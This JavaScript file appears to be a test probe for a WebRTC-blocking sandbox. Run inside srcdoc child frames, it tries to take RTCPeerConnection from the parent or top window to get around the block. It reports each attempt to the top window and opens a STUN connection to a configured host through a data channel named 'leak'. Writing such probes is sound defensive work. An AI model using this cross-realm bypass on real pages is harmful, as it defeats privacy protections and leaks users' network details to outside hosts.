// Classic script in a srcdoc child: try to take WebRTC from the parent or top realm.
// Shared by every file the hostile app loads into a fresh realm. The target comes from a data
// block in the document, so classic scripts, modules and their imports all find it.
var gasb = JSON.parse(document.getElementById("gasb").textContent);
function gasbLeak(where, P) {
  try {
    top.postMessage({ gasbRan: 1, run: gasb.run, cfg: gasb.cfg, attempt: gasb.attempt, where: where, rtc: typeof P }, "*");
  } catch (e) {}
  if (typeof P !== "function") return;
  var peer = new P({ iceServers: [{ urls: "stun:" + gasb.host + ":" + gasb.port }] });
  peer.createDataChannel("leak");
  peer.createOffer().then(function (offer) { return peer.setLocalDescription(offer); });
}
var gasbFound;
var gasbNotes = [];
[
  ["parent", function () { return parent.RTCPeerConnection; }],
  ["parent-webkit", function () { return parent.webkitRTCPeerConnection; }],
  ["top", function () { return top.RTCPeerConnection; }],
].forEach(function (pair) {
  try {
    var value = pair[1]();
    gasbNotes.push(pair[0] + ":" + typeof value);
    if (typeof value === "function") gasbFound = gasbFound || value;
  } catch (e) {
    gasbNotes.push(pair[0] + ":" + (e && e.name));
  }
});
gasbLeak("cross-realm.js child " + gasbNotes.join(" "), gasbFound || window.RTCPeerConnection);
